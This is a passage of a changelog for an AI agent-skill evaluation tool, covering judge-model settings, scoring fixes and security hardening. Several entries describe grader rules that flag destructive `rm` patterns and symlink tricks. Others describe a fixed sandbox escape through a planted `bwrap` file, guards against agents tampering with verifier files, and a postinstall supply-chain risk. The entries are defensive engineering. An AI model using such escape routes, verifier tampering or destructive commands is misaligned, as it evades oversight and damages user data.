  "This response_format type is unavailable now", can score Tier 3 instead
  of failing every judge call (fixes #207).
- External scanners no longer crash the scan when they print bytes that the
  selected text codec cannot decode (for example a Windows traceback with a
  CJK path). Those bytes are replaced, so the captured output is never `None`,
  and valid output keeps the selected codec and universal-newline handling.
- The Tier 1 LLM rubric gives reasoning models (DeepSeek R and V4, OpenAI o1,
  o3, o4 and GPT-5 families, and models named "reasoning") a 32,768-token
  budget instead of the default 16,384, giving hidden reasoning more room
  before the rubric JSON is emitted. The budget follows the model each request
  resolves to, is capped at 16,384 on the Anthropic provider, and an explicit
  `max_tokens` overrides this default, subject to provider and model limits.
- `doctor --env-mode docker` and Tier 3 runs on Windows now find the Harbor
  CLI installed next to the active interpreter as `harbor.exe` or
  `harbor.cmd`, instead of reporting "harbor CLI not found".
- Tier 3 records `accuracy` and `goal_accuracy` as N/A when an eval case has
  no reference answer, and `behavior_check` as N/A when it has no expected
  behavior, without calling those judges. `skill_execution` and
  `skill_efficiency` are N/A in a baseline arm with no skill it could activate;
  staged acceptable alternatives keep them applicable. Scores and lift exclude
  explicitly marked N/A metrics, while Security remains required and missing
  or failed evidence stays incomplete. Pass-rate lift uses the metrics shared
  by both arms, so activation alone cannot create lift.

- On Windows, repository root and source-link detection no longer break for
  repositories in non-ASCII folders: Git output is decoded as UTF-8 instead of
  the locale code page.
- Private plugin risk checks preserve PowerShell semantics in hook conditions,
  grants, findings and remediation; denying Bash no longer hides a PowerShell
  grant.
- CI quality thresholds apply to every parallel scan worker. Report overviews
  and detailed reports surface failed quality gates ahead of advisory findings,
  with links to the check that needs attention.
- Tier 2 caps every intra-skill embedding chunk at 3,000 characters, preserves
  meaningful short tails and actual Python docstring source ranges, and avoids
  counting pieces of one original chunk as duplicates of each other. Oversized
  Markdown sections are packed by paragraph, so short labels and fragments stay
  attached to their neighbours, source ranges retain blank-line gaps, and findings
  list a split source once.
- Local-mode verifier uploads now copy directly to the absent destination,
  avoiding an unnecessary rollback snapshot of an empty tests directory.
  Inputs and rewritten scripts are prepared privately before publication,
  so failed uploads preserve existing verifier files. Missing or invalid
  sources fail rather than creating an empty verifier directory. Per-step
  verifier uploads retain shared test files, with step files taking precedence.
  After any command runs, the next upload replaces the tests directory, so
  files or links the agent left there cannot change verification.
- Harbor's standalone verifier now runs on Python 3.9 task images after sharing
  deterministic checks with the host evaluator, and honours HTTP-date
  `Retry-After` headers there. CI scores a sample trajectory with the packaged
  verifier on a real Python 3.9 interpreter to retain this compatibility.
- With `--stop-on-pass`, a retained Harbor agent timeout followed by a matching
  completed attempt no longer invalidates the scored result. Timeout rewards
  remain excluded, failure history is retained, and the JSON summaries
  distinguish scored, recovered, and intentionally skipped attempts. Recovered
  timeouts are reported under `recovered_trial_failures` and
  `historical_job_failures` instead of as active failures. Other execution failures and
  incomplete comparisons still fail validation.
- Plain removal of recognized regenerable caches no longer receives the Tier 3
  destructive-command penalty. Dynamic commands, mixed targets and other
  destructive operations retain their existing classification in both verifiers.

- Rubric evaluation preserves the original `SKILL.md` text without adding YAML
  separators and includes reachable local Markdown guides under their source
  paths. Required guidance is collected before optional previews, with cycle
  detection, secure contained reads, verified file-alias deduplication, a
  256-document ceiling, and the existing
  3,000-byte per-file / 30,000-byte supplementary limits. Missing, unsafe, or
  oversized required guidance stops judging without a score or provider request
  ([#233](https://github.com/NVIDIA/SkillEvaluator/issues/233)).

- PII credential findings mask their values and source lines. GitHub CI stages
  scanner output privately, redacts recognized credential values from retained
  reports and logs, and withholds detailed output when redaction cannot finish.
- Local Claude Code trials retain Harbor's instruction environment variables so
  prompts reach `claude --print`. The exception accepts only the legacy
  `HARBOR_INSTRUCTION` name and Claude Code's UUID-named instruction variable;
  protected paths, loader controls, and unrelated Harbor variables retain their
  existing filtering ([#245](https://github.com/NVIDIA/SkillEvaluator/issues/245)).

- Tier 3 reports preserve unavailable evaluator lift as `null` when no baseline
  ran, rather than reporting a measured zero. CLI evaluator tables display
  missing or unavailable scores as `n/a` without interrupting JSON and HTML
  report generation; measured zeroes retain their numeric formatting
  ([#240](https://github.com/NVIDIA/SkillEvaluator/issues/240)).

- Tier 3 HTML reports no longer label a recorded baseline as missing. When an
  agent or dimension has a baseline score but no comparable lift, for example
  because the arms used different score policies or no case kept matching judge
  models, the dimension grid, agent scorecards, and Skill Lift card now say
  "comparison unavailable" instead of "no baseline". Rows with no baseline
  score, such as `--skip-baseline` runs, keep "no baseline".

- Explicit searches of `/` (`find`, `grep -r`, `rg`, `ag`, `du` and `tree` with a
  `/` operand, and native search tools rooted at `/`) now count as wasted tool
  calls whether or not they name the expected skill or script, including when
  output is redirected or the search runs inside `sh -c`. Host and bundled
  scoring agree, while scoped searches and slash-valued patterns retain their
  classification.

- Tier 3 `claude-code` trials no longer hang until the agent timeout after the
  agent has already answered. Claude Code moves a shell command that outlasts
  its Bash timeout to the background, and a headless run waits for background
  commands before it exits, so a command that never finishes (for example a
  `grep -r /` search for a missing skill) held the trial open and the case was
  recorded as an unscored agent timeout. Generated and native tasks now set
  `CLAUDE_CODE_DISABLE_BACKGROUND_TASKS=1` in the task environment for every
  env mode, so each command finishes in its turn or is stopped at Claude Code's
  Bash timeout (2 minutes unless the agent requests a longer one). Neither
  `harbor.runtime_env` nor a native task's `[environment.env]` can turn
  background tasks back on, and other agents ignore the variable. A skill whose
  single commands need longer can raise Claude Code's default with
  `BASH_DEFAULT_TIMEOUT_MS` in `harbor.runtime_env`.

- PII email scans recognize all RFC 2606 reserved domains, including their
  subdomains, mixed-case forms, trailing dots, and prose ellipses. A local-part
  boundary prevents quadratic rescanning of long excluded addresses. Ordinary
  addresses on the same line and domains that merely resemble placeholders remain detectable
  ([#244](https://github.com/NVIDIA/SkillEvaluator/issues/244)).

- A skill that exceeds a Tier 2 context-deduplication work limit (more than
  512 content chunks, too much pairwise comparison work, or an LLM-review limit:
  more than 50 candidate clusters, more than 64 members in one cluster, or an
  oversized per-cluster or total review prompt) is now reported as
  **INCOMPLETE** instead of failing with a CRITICAL `chunk_count_limit`,
  `scalar_comparison_limit`, `llm_cluster_count_limit`,
  `llm_cluster_member_limit`, `llm_prompt_size_limit`, or
  `llm_total_prompt_size_limit` finding. Those findings read as duplicate
  content in the skill and showed `FAILED` with "Publication blocked" in
  BENCHMARK.md, and a policy severity override could downgrade them into a pass
  with no duplicate analysis. Exit codes are otherwise unchanged. An execution
  error names the limit, and the JSON report records it under `work_limit`.

- Tier 3 security grading preserves ordinary nested `/tmp` cleanup, including
  child operands with trailing slashes, unless the current or an earlier
  execution action contains recognized symlink-creation syntax (`ln -s`,
  `cp -s`, `os.symlink`, `Path.symlink_to`, literal Python subprocess argv
  launching `ln`/`cp`, or `fs.symlink`/`fs.symlinkSync`). With that evidence,
  both graders withhold nested-cleanup exemptions and report critical
  destructive-command findings with a security score of 0.0; unlinking a
  final leaf remains exempt. This conservative signal applies across the
  trace, including after link moves or replacements, without inspecting the
  filesystem or proving a link's destination or creation success. Unobserved
  or pre-existing symlinks are not detected by this policy. Lexical path escapes
  and unresolved or `xargs`-supplied deletion targets remain flagged. Searches,
  script arguments, and unexecuted heredoc data do not supply link evidence;
  Python and Node call syntax is inspected only in executable inline source
  or a recognized program supplied directly through standard input. Comments
  containing apostrophes do not hide actual link calls. Later and multiple
  heredocs, `cat` pipelines into interpreters, and common shell startup options
  retain link detection. Plain `;`, `&&`, `||`, and newline sequences apply
  evidence in command order, so later link creation does not regrade earlier
  cleanup in the same call. Loops, functions, traps, background jobs and other
  compound syntax keep conservative whole-action evidence; unrelated link
  creation can still affect later nested cleanup and remains a policy tradeoff.
- Tier 3 security grading no longer grants temporary-cleanup exemptions to
  destructive `rm` commands launched through `xargs`, whose additional targets
  may come from standard input or an argument file. Both graders recognize
  common options and wrappers while preserving separate cleanup commands.
  Input contents are not evaluated, so this conservative policy also flags
  legitimate scoped cleanup such as
  `find /tmp/cache -name '*.pyc' | xargs rm -f` as a critical destructive-command
  finding with a security score of 0.0.
- Tier 3 security grading now normalizes deletion targets before exempting
  temporary-directory cleanup. Paths such as `/tmp/../workspace` and commands
  mixing temporary and non-temporary targets receive destructive-command
  findings in both the host checker and bundled Harbor verifier. Destructive
  `rm` fragments with no parsed target are also flagged, preserving detection
  of deletions assembled from strings. Temporary cleanup inside backtick
  command substitutions, or followed by shell comments and file-descriptor
  redirections, no longer produces false destructive-command findings. Targets
  after heredoc and here-string redirections are still checked; the input word
  of a redirection is not treated as a deletion target.
  Case-arm/subshell terminators and unrelated comments, ANSI-C literals, or
  heredoc data no longer remove the cleanup exemption. Command substitutions
  used as redirection words do not hide later deletion targets. Unquoted
  `/tmp` deletion targets containing variables, command substitutions, or
  brace expansions (for example standalone `rm -rf /tmp/build-$$`) no longer
  get the cleanup exemption because their destinations remain unresolved.
  Operandless `xargs rm` invocations remain detectable when unrelated syntax
  or parser budgets prevent a complete parse; the fallback uses a bounded
  command span to avoid excessive backtracking on long actions.
- Tier 3 error recovery now scores unrecovered command failures as zero and
  includes them in fault counts and failure verdicts/report reasons. Host and
  bundled verifier detection agree and use a result's execution status when it
  has one: a Codex exit code, a whole `exit code N` line, or Harbor marking a
  Claude Code result as successful. Only results without a status, such as
  OpenCode's, are judged by their text: tracebacks, `error:` lines, pytest,
  jest, go test, tsc and npm failures and OpenCode's timeout note count, while
  `0 errors`, exception handlers, numeric timeout settings and type annotations
  do not. Exit-1 probes with no other output (`grep`, `rg`, `test`, `diff`,
  `cmp`, `command -v`, `which`, `git diff --quiet`, including `grep -c` zero
  counts, `/dev/null` redirects, a leading `cd` or `pwd` and pipelines) remain
  clean. Recovery matches whole command words after a leading `cd`; beyond the
  original five-call retry window, only a successful repeat of the same command
  and arguments counts.
- Catalog validation now includes nested and lowercase skill manifests, skips
  generated directories, and stops at skill boundaries to avoid validating
  bundled templates as separate skills. External linked directories containing
  skills and unreadable directories appear as failures without stopping other
  skills; links back into the catalog are ignored. Linked manifests retain
  direct-target behavior, plugin discovery errors produce findings, and reports
  and external Tier 3 results preserve catalog-relative paths for skills with
  the same basename.
- Tier 3 runs now write a Tier 3-scoped `tier3-benchmark.md` alongside HTML,
  named so publication tooling does not treat it as a `BENCHMARK.md` card. It
  states that Tiers 1 and 2 are not covered by the report, separates the Tier 3
  result from an unassessed publication decision, and displays a completed
  agent's score and comparable lift when another agent fails. Failure warnings and the full publication checks remain unchanged.

- Changing finding severities through a policy no longer clears an independent
  quality-score threshold failure. A score below `--min-score` still fails,
  and its reason appears in the terminal, HTML, benchmark, and JSON reports.
- Tier 3 on Windows passes `PROGRAMFILES`, `PROGRAMW6432` and `PROGRAMDATA` to
  Harbor, so Docker Desktop finds its `compose` plugin, and passes
  `PYTHONUTF8` and `PYTHONIOENCODING` so Python UTF-8 mode reaches Harbor on
  non-UTF-8 locales.
- On native Windows, generated Tier 3 `test.sh` files and the grader starters
  from `init-custom-grader` and `init-harbor-task` are now written with LF line
  endings. They were written with CRLF, which broke the `#!/bin/bash` shebang
  and `set -euo pipefail` in the Linux container, so the verifier failed
  before grading. The repository's `.gitattributes` also keeps `*.sh` files LF
  in Windows checkouts.
- A `SKILL.md` `metadata` value that is not a mapping, such as `true`, `1.5`, a
  date, or a list or string containing `author` or `tags`, no longer crashes
  the quality check with a `TypeError`, which aborted `validate`, `tier1`, and
  `quality-check` before any report was written. The schema check reports the
  malformed `metadata`, and the quality score counts `metadata.author` and
  `metadata.tags` as missing, as it already did for other non-mapping values.
- A `SKILL.md` over the recommended 5,000-token budget now gets a MEDIUM
  `quality_efficiency` finding instead of a HIGH one. The HIGH finding failed
  the quality check, and with it `validate`, `tier1`, and `quality-check`, even
  when the quality score met `--min-score`. The 15-point Efficiency deduction is
  unchanged, so a large skill still fails when its score falls below the
  minimum.
- `--llm` security scans on the `nv_build` provider now run SkillSpector with
  `SKILLSPECTOR_PROVIDER=nv_build` instead of `openai`, so SkillSpector sizes
  requests from its NVIDIA Build model registry. A Build model with a smaller
  output cap, such as `openai/gpt-oss-120b` (16,384 tokens), no longer gets
  SkillSpector's 32,000-token fallback budget, which can exceed what the
  endpoint accepts and leave the LLM security stage incomplete. An explicit
  `SKILLSPECTOR_PROVIDER=nv_build` gets the same mapping. The key still reaches
  SkillSpector only as `OPENAI_API_KEY`, with `OPENAI_BASE_URL` set to the
  public Build endpoint.

### Security

- Refresh locked AnyIO, certifi, and PyJWT dependencies used by source and CI
  installations, and update Streamlit and Pillow for the optional dashboard.
  Published package dependency ranges are unchanged.
- Plugin inventories and findings now redact credentials embedded in declared
  component paths, including invalid or unsafe references, before recording
  their names, locations and metadata.
- Linux local mode now launches Bubblewrap by the absolute path that passed its
  smoke test instead of a bare `bwrap`. The bare name was looked up on the host
  `PATH` for every command, from that command's working directory (the
  writable trial workspace by default), so a relative `PATH` entry such as `.`,
  an empty entry, or `./node_modules/.bin` let a `bwrap` file created by an
  earlier sandboxed command run outside the sandbox. A `bwrap` symlink on
  `PATH` is resolved to its target before the smoke test, and the local-mode
  isolation message names that resolved path.

### Development

- The staged Harbor verifier reuses the shared log-secret redactor, guarded
  by the Python 3.9 verifier smoke check.
- Python 3.13 and 3.14 CI test jobs run in parallel with `pytest -n auto`;
  the Python 3.12 coverage job remains serial.
- Streamed-execution cleanup tests wait for descendant processes to exit
  before asserting termination, avoiding a race on macOS.

## 0.6.0 - 2026-10-20

### Added

- Optional `skillevaluator dashboard` tables for comparing saved Tier 3 reports
  and retained runs across skills, models, harnesses, recorded harness
  features, and skill conditions. Paired with/without differences cover score,
  pass@k, tokens, and agent execution time, plus USD cost when retained runs
  record it; the performance table also shows per-trial means alongside
  totals. Comparisons require matching complete trial coverage (repeated
  attempts pair by case, as in the HTML report) and name the reason when a
  pair is not comparable. Inputs are read once and reused between
  interactions (**Reload reports** re-reads them); browser uploads are limited
  to 16 MB. Install it with the `dashboard` extra.
- Tier 3 support for Harbor GKE execution mode (`--env-mode gke`) and `--ek`
  argument forwarding. API keys, bearer tokens, and passwords passed in `--ek`
  keys or values are rejected to keep credentials out of process listings, while
  configuration such as rate limits and token counts is preserved. Cluster
  infrastructure settings in skill configs are rejected to enforce security
  boundaries in favor of host environment variables and CLI flags.
- Claude Code live agent routing for Google Cloud Vertex AI
  (`CLAUDE_CODE_USE_VERTEX=1`, `ANTHROPIC_VERTEX_PROJECT_ID`, `CLOUD_ML_REGION`),
  with redirect-blocking preflight probes, case-insensitive model alias
  resolution, and explicit trusted-skill opt-in (`SKILLEVALUATOR_GKE_ALLOW_WORKLOAD_IDENTITY=1`
  or `--ek allow_workload_identity=true`) when using single-pod GKE Workload Identity.
- Fail-closed validation for skill-authored MCP server configurations
  (`evals/environment/mcp_servers.toml` and `mcp_servers.json`) that blocks
  operator/provider credential references and literal secrets, while allowing
  operator-approved MCP endpoints and non-LLM secrets via
  `SKILLEVALUATOR_ALLOWED_MCP_HOSTS` and `SKILLEVALUATOR_ALLOWED_MCP_SECRETS`.
- The HTML report's Tier 1 card now shows the SkillSpector version that ran
  the security scan (for example `SkillSpector v2.12.0`), and the embedded
  report JSON records it as `skillspector_versions`. Findings depend on the
  scanner release, so reviewers can tell which SkillSpector produced them
  without rerunning the scan. The version is shown even when the report omits
  its timestamp.
- `--env-mode kata` runs Tier 3 trials through the hardened Docker backend with
  every task service in a Kata Containers microVM. It requires a Linux host with
  `/dev/kvm` and a Kata runtime registered with Docker, and accepts only the
  `kata_runtime` and `kata_dns` environment kwargs. Image builds still run on
  the host, and tasks with Compose sidecars are rejected.
- `--env-mode runta` and `--env-mode mosaic` run Tier 3 trials on Harbor's Runta
  and Mosaic backends. Runta's `mode` and Mosaic's `volume`, `persist`,
  `enable_ssh`, `build_args`, and `build_target` kwargs are reserved because they
  bypass the task image or let state and access outlive one isolated trial.

### Changed

- SkillSpector now has its own default model per provider instead of
  following the chat default, so chat-default upgrades no longer reach
  SkillSpector before it supports them. An explicit `SKILL_EVAL_LLM_MODEL`
  still reaches it, and `SKILLSPECTOR_MODEL` still overrides both. The bridge
  forwards your `SKILLSPECTOR_MODEL_<SLOT>`, `SKILLSPECTOR_MODEL_REGISTRY` and
  `SKILLSPECTOR_REASONING_EFFORT` settings (never `SKILLSPECTOR_TEMPERATURE`),
  defaults the reasoning effort to `medium` for GPT-6 models, and records the
  requested `skillspector_model` and `skillspector_reasoning_effort` next to
  `skillspector_version` in the security result.
- Install instructions and the missing-scanner hint now pin SkillSpector to
  `v2.12.0` instead of its default branch.
- GPT-6 models get the GPT-5 request shape everywhere SkillEvaluator calls a
  model: no `temperature`, and `max_completion_tokens` on the native OpenAI
  endpoint. Gateway catalog IDs such as `aws/anthropic/bedrock-claude-opus-5`
  are recognized as the Claude model they name.
- Output-token limits are sized per model family. OpenAI reasoning models get
  at least 32,768 tokens; other models get 16,384 for `--llm-verify`, rubric
  evaluation, deduplication verdicts and judges, 8,192 for report suggestions
  and 16,000 for dataset generation. On the Anthropic API, Claude Opus 4 and
  4.1 stay at the 8,192 tokens the Anthropic SDK allows without streaming.
- Reasoning effort is sent only to GPT-6 models and to Claude 5.5 or later on
  the Anthropic API: `high` for `--llm-verify`, `medium` for rubric evaluation,
  deduplication verdicts and judges.
- Rubric evaluation and deduplication verdicts request structured output. The
  verifier and deduplication prompts ask for `rationale` instead of
  `reasoning`; replies that still say `reasoning` are accepted.
- The `goal_accuracy` RAGAS scorer is skipped for GPT-5 and GPT-6 judges, which
  reject its sampling settings.
- `run_config.json` records the judge reasoning effort, and each standard
  judge's details record `judge_model_used`, `judge_reasoning_effort` and
  `judge_fallback_used`. Skill lift leaves out a case whose two conditions were
  judged by different models and counts it in `judge_mixed_cases`.
- Removed the unused `CONTENT_DEDUP_LLM_*` constants and `LLM_VERIFY_MODEL`; an
  LLM client built from explicit credentials uses the provider default model.
- Tier 3 pins the agent CLIs Harbor installs: Codex 0.161.0 and Claude Code
  2.1.292, instead of the latest release. Claude Code runs Claude 5.5 and later
  models with `reasoning_effort=medium`; Codex keeps `high`. Local mode keeps
  your installed CLIs and fails a trial early when they are too old for the
  model: Claude 5.5 needs Claude Code 2.1.280 or newer, and GPT-6 needs Codex
  0.159.1 or newer.
- OpenAI-compatible gateway agent defaults: Codex moves to
  `openai/openai/gpt-6.1-sol` and Claude Code to
  `aws/anthropic/bedrock-claude-opus-5-5`. OpenCode stays on
  `nvidia/nvidia/nemotron-3-super-120b-long-ctx`, no longer tied to the gateway
  chat default. Claude Code on the shared gateway key runs with
  `CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS=1`, so gateways that forward to
  another provider do not reject its pre-release request fields.
- The OpenAI default model moves from `gpt-5.6-sol` to `gpt-6.1-sol` for chat,
  judging, Codex and SkillSpector, which runs it at `medium` reasoning effort,
  so the effort values above apply to the OpenAI defaults. OpenCode keeps
  `openai/gpt-5.6-sol` unless `SKILL_EVAL_LLM_MODEL` is set, because
  GPT-6.1 Sol supports tool calls only on the Responses API.
- The Anthropic and Bedrock default models move from Claude Opus 5 to Claude
  Opus 5.5 (`claude-opus-5-5` and `us.anthropic.claude-opus-5-5`) for chat,
  judging and Claude Code. On the Claude API they get the effort values above
  and server-side refusal fallback, and Claude Code runs them at
  `reasoning_effort=medium`.
  SkillSpector stays on `claude-opus-5` and `us.anthropic.claude-opus-5`, which
  SkillSpector v2.12.0 supports.
- Docker Claude Code and Codex containers no longer get the distribution
  `nodejs` and `npm` packages from agent setup, except on Alpine images. On
  Debian-based images, including the default eval image, those packages also
  provided `npx`, `gcc`, `g++`, and `make`. Claude Code containers now have no
  Node.js unless the image provides it, and Codex's own Node.js is on `PATH`
  only for the Codex process. Skills whose scripts, tasks, or stdio MCP servers
  need these tools must install them through `scripts/apt-packages.txt` or a
  custom `evals/environment/Dockerfile`.
- Exposed `kata`, `runta`, and `mosaic` as the 24th, 25th, and 26th Harbor 0.24
  backends alongside local mode. `cua-cloud`, `opensandbox`, `hf-sandbox`,
  `podman`, `prime`, and `smol` remain disabled.
- The public benchmark gate (`scripts/ci/check_public_benchmarks.py`) now
  requires a `PASS` card to record its `Source digest` and `Tier 3 run ID`.
  `PASS` cards rendered by earlier releases fail the scan until they are
  regenerated; earlier `FAIL`, `NEUTRAL`, and `INCOMPLETE` cards without those
  lines are still accepted, and the lines are validated whenever present.
- Report output must be outside the publication target. An explicit
  `--output-dir` inside the evaluated skill is now rejected; use an external
  directory. A default in-target `reports/` location relocates to an
  authenticated sibling `<skill>-reports` (or `<catalog>-reports`), refuses
  unowned collisions, and is excluded from Tier 3 runtime staging. Report roots
  inside the target repository or an included-skill root are excluded from
  linked or full-repository context only after they are reserved or
  authenticated as generated output, so an authored subtree is never silently
  omitted.
- A custom Tier 3 `--results-dir` inside the evaluated skill is now rejected;
  use the canonical `evals/results` path or an external results root.
- `validate --block-on-agent-eval` now passes the exit gate only for a completed
  Tier 3 `PASS` verdict with complete attempt coverage. `NEUTRAL` and `FAIL`
  verdicts exit 1; previously any completed, scored run passed.

### Fixed

- Tier 3 reports an inconclusive result when every observed positive with-skill
  trial has zero activation, and omits skill-lift comparisons for that agent.
  Activation counts are reported separately; negative controls and missing
  evidence do not imply that the skill was never loaded. The skill-execution
  score is zero when positive activation fails, so unrelated successful checks
  cannot inflate it to 0.5 (fixes #208). Benchmark cards and dashboard comparisons
  preserve this eligibility rule, and multi-agent HTML labels explain why lift
  is unavailable. Mixed-agent reports retain advice from the best eligible
  agent without attributing never-activated trials to skill quality.
- Tier 3 now uses one versioned, equal-weight five-dimension overall-score
  policy across Harbor rewards, pass@k, Skill Lift, reports, comparisons, and
  best-agent selection. Previously, some paths averaged all six evaluators
  directly while reports averaged five dimensions, which gave Effectiveness
  two votes and could reverse the reported lift direction. Current artifacts
  persist `skill-evaluator-dimension-mean-v1`; legacy and partial artifacts
  retain their historical semantics. Conditions keep their own recorded metric
  sets; overall lift and best-agent rankings are omitted across different
  standard metric sets while individual scores are preserved, and
  `tier3 compare` refuses standard agents with different policies or metric
  sets. Custom-only agents keep their grader's own overall and are ranked and
  compared against standard agents
  (Relates to [#61](https://github.com/NVIDIA/SkillEvaluator/issues/61)).
- Preserve explicit Claude and OpenCode read failure metadata in reconstructed
  ATIF trajectories. Failed isolated SKILL.md reads and failed native Skill
  calls lose credit; compound shell failures and shell reads whose path may
  expand to several files (braces, globs, `$` or backticks) remain ambiguous
  and retain prior credit in host and verifier grading. Unattributed errors do
  not cancel successful reads, and shell reads count dash-prefixed filenames
  after `--`.
- Tier 1 pyproject dependency audits now inspect static target declarations
  rather than the evaluator environment. Exact direct pins (including optional
  groups) are queried without installation or build-script execution;
  unresolved declarations and invalid scanner evidence are incomplete.
- Tier 1 PII scanning now includes `.mdc` rules and workflows.
- Tier 3 negative-case accuracy excludes inapplicable skill identification and
  records its scoring policy. Reports separately expose measured token and
  agent execution-time differences with complete matching-arm coverage, while
  efficiency continues to measure routing and productive tool use.
- Derive accuracy scores from complete criterion verdicts in both judge
  runtimes (passing applicable criteria divided by applicable criteria), so an
  inconsistent model-supplied total cannot distort Skill Lift. Correct the
  Harbor prompt example to score five passing criteria as 1.0.
- Include schema-valid ATIF message content parts in final answers, conversation
  summaries, and judge evidence references in the host and Harbor verifier.
  Image and audio parts use markers without exposing their source paths.
- Preserve scored Harbor trials when agent answers mention authentication errors
  and per-step token usage is present but aggregate ATIF token metrics are absent
  or zero. Explicit runtime exceptions and error events still invalidate trials.
- Safety-classifier refusals, content filters and output-token truncation are
  detected instead of being read as empty or malformed output. `--llm-verify`
  and rubric evaluation report the cause, and `--llm-verify` keeps the
  complete verdicts of a truncated reply. Claude 5.5 or later requests to the
  native Claude API use server-side fallback to Claude Opus 4.8. In the Harbor
  verifier, Bedrock retries a filtered Claude 5.5 reply on Claude Opus 4.8, and
  a refusal or empty judge reply moves on to the next
  `LLM_JUDGE_FALLBACK_MODELS` entry.
- The Harbor verifier's last-resort judge model follows the selected provider.
  With no judge or chat model configured, it used to request an OpenAI model
  from Anthropic, Bedrock, NVIDIA Build and gateways. The unused host-side
  `llm_judge.DEFAULT_JUDGE_MODEL` constant is removed.
- Fixed Docker Codex and Claude Code setup wasting its timeout installing
  distribution Node/npm before Harbor's own installers. Native, gateway Codex,
  and NVIDIA Build agents now provision Node/npm only on the installer branches
  that need them, while preserving installed-agent and version-pin checks.
- Preserved multiline skill descriptions when saving and loading Tier 2
  embedding catalogs. Descriptions can contain line breaks and tabs, while
  catalog identifiers and other control characters remain strictly validated.
- Brought the published documentation in line with 0.5.0. It now covers how
  standard grading builds judge evidence and rebuilds trajectories from
  OpenCode and Codex logs, structured judge output and retries, the evidence
  budget and judge time-budget variables, and the Harbor process environment.
  The CLI reference adds `validate --workers`, the full `--env-mode` list, and
  the exit codes the CLI actually returns (`0`, `1`, `2`).
- `BENCHMARK.md` publication verdicts now require completed Tier 1 and Tier 2
  execution evidence by default (Tier 1 must cover every default check that
  applies to the content type, so a run narrowed with `--checks` cannot
  certify publication), conservatively resolve conflicting peer
  policy and Tier 3 result metadata, bind every tier and policy claim to one
  versioned source-tree digest, preserve the Tier 3 run ID, persist an explicit
  publication status in JSON and HTML, and reject
  publication `PASS` cards whose decision evidence is missing, incomplete,
  linked, or hidden in raw HTML. Tier 3 evidence now cross-checks complete
  per-condition attempt and error records, and the public-card gate rejects
  ambiguous structural headings, browser-rendered decision-text aliases, and
  literal or entity-encoded Unicode control/format characters. The source
  identity is read without following links before and after each producer,
  follows the host filesystem's case aliases, and records a bounded
  source-change marker. Tier 3 runs that stage repository context, external
  reference or workspace skills, or task inputs with `.git`, `.venv`,
  `__pycache__`, or `node_modules` entries remain runnable but cannot certify
  publication, and neither can a target whose authored paths below the root
  use names that Tier 1 skips (such as `references/results/`).
- Clean and not-applicable License, Code Risk, Secrets, and Dependency Audit
  runs now record structured execution evidence, so legitimate built-in Tier 1
  results can satisfy publication without relying on findings or errors.
- Skip reasons are bounded, control-free, and escaped in reports and in the
  terminal, so oversized metadata, Rich markup, or terminal escape sequences
  cannot corrupt them. Reports show one line; the pipeline view keeps the
  reason's line breaks.
- SkillSpector issue paths with NUL bytes or lone surrogates now make the
  security scan incomplete instead of being accepted.
- The public benchmark gate rejects `PASS` cards with placeholder identities,
  malformed or future evaluation dates, a missing Tier 3 run ID, hostile
  benchmark-policy metadata, or environment-label substitutions in required
  proof fields.
- Hardened Tier 3 HTML and Markdown reporting against recursive or malformed
  display metadata, Markdown structure injection, and inline-JavaScript
  injection through untrusted agent or skill names.

### Security

- The docs-publishing workflow, the only one that passes a secret to a step,
  now pins `actions/checkout` to a commit SHA, declares
  `permissions: contents: read`, and sets `persist-credentials: false`.
  `dco.yml` no longer persists checkout credentials either.
- Docs are now published with the same Fern CLI version they are validated
  with. Both workflows install the CLI from `fern/package.json` and its
  committed lockfile; a test checks that the pin matches `fern/fern.config.json`.
- Workflow hardening guards now glob `.github/workflows/` instead of a
  hardcoded two-file list, so every workflow — including any added later — must
  pin each action to a commit, avoid persisting checkout credentials, and
  declare a `permissions:` block. The guards also cover job-level
  `permissions:` overrides and job-level reusable-workflow `uses:` references,
  neither of which the step-level checks reached.
- The Fern CLI is now installed from a committed lockfile, `fern/package-lock.json`,
  with `npm ci --prefix fern --ignore-scripts --omit=optional`, and both workflows
  invoke `./fern/node_modules/.bin/fern` rather than a binary on `PATH`. Previously
  `publish-docs.yml` ran `npm install`, which re-resolves every transitive
  dependency from semver ranges on each run: pinning `fern-api`'s own version
  pinned nothing beneath it. `@scarf/scarf` — reached through `fern-api`'s
  optional dependency on `@boundaryml/baml` — declares a `postinstall` script.
  The install step did not receive `FERN_TOKEN`, but its resulting CLI was later
  run in the token-bearing publish step. The lockfile pins every package to an
  exact version and integrity hash, `--ignore-scripts` stops lifecycle code
  running, and `--omit=optional` (which npm honours for this local install, but
  silently ignores for a `--global` one) leaves `fern-api` alone in the tree.
  Guards now permit only the reviewed lockfile install command in workflows,
  check the Fern manifest and lockfile dependency inputs, and require
  `fern/package.json`, `fern/package-lock.json`, and `fern/fern.config.json` to
  name the same CLI version. Fern dependency and config changes run the full
  CI lane, including dependency review, while `fern check` runs in both lanes.
  The developer-facing install instructions
  (`docs/README.md`, `docs/AGENTS.md`, `docs/developer-guide.mdx`) use the same
  lockfile install, so a contributor or agent following them gets the tree CI runs.
- The action-pinning guard now accepts a same-repo composite action or
  reusable workflow (`uses: ./...`) without requiring a commit SHA, since
  GitHub always resolves a local reference from the caller's own commit and
  nothing about it can float. A local reference that escapes the repository
  (e.g. `./../outside`) or carries an `@ref` (a syntax local references don't
  have) is still rejected, and a `docker://` reference is unaffected by the
  exemption.

## 0.5.0 - 2026-10-06

### Added

- Transparent HTTP 429 (rate-limiting), transient 5xx, and timeout recovery for
  LLM judges in both the Harbor container verifier (`eval.py`) and host runtime
  (`LLMClient`). Features zero-dependency full jitter exponential backoff,
  RFC-7231 `Retry-After` header parsing, finite-value environment overrides
  (`SKILL_EVAL_LLM_MAX_RETRIES`, `SKILL_EVAL_LLM_RETRY_BASE_DELAY`, and
  `SKILL_EVAL_LLM_RETRY_MAX_DELAY`), and
  automatic container forwarding via Harbor `task.toml`, and a per-judge
  verifier time budget that leaves room for failure artifacts, without altering
  benchmark metrics or scoring formulas.
- Provider-aware structured JSON schema enforcement (`response_format` for
  OpenAI-compatible / Gemini Vertex / NVIDIA NIM endpoints and `output_config`
  for Anthropic `/v1/messages`) across the custom `judge_accuracy`,
  `judge_goal_accuracy`, and `judge_behavior_check` paths, with automatic
  schema-specific `HTTP 400`/`422` downgrade and per-target memoization
  (`_SCHEMA_UNSUPPORTED_TARGETS`), boolean prompt alignment, and a guard for
  missing `message` fields on reasoning token exhaustion. The canonical OpenAI
  RAGAS goal scorer retains its separate scoring path.
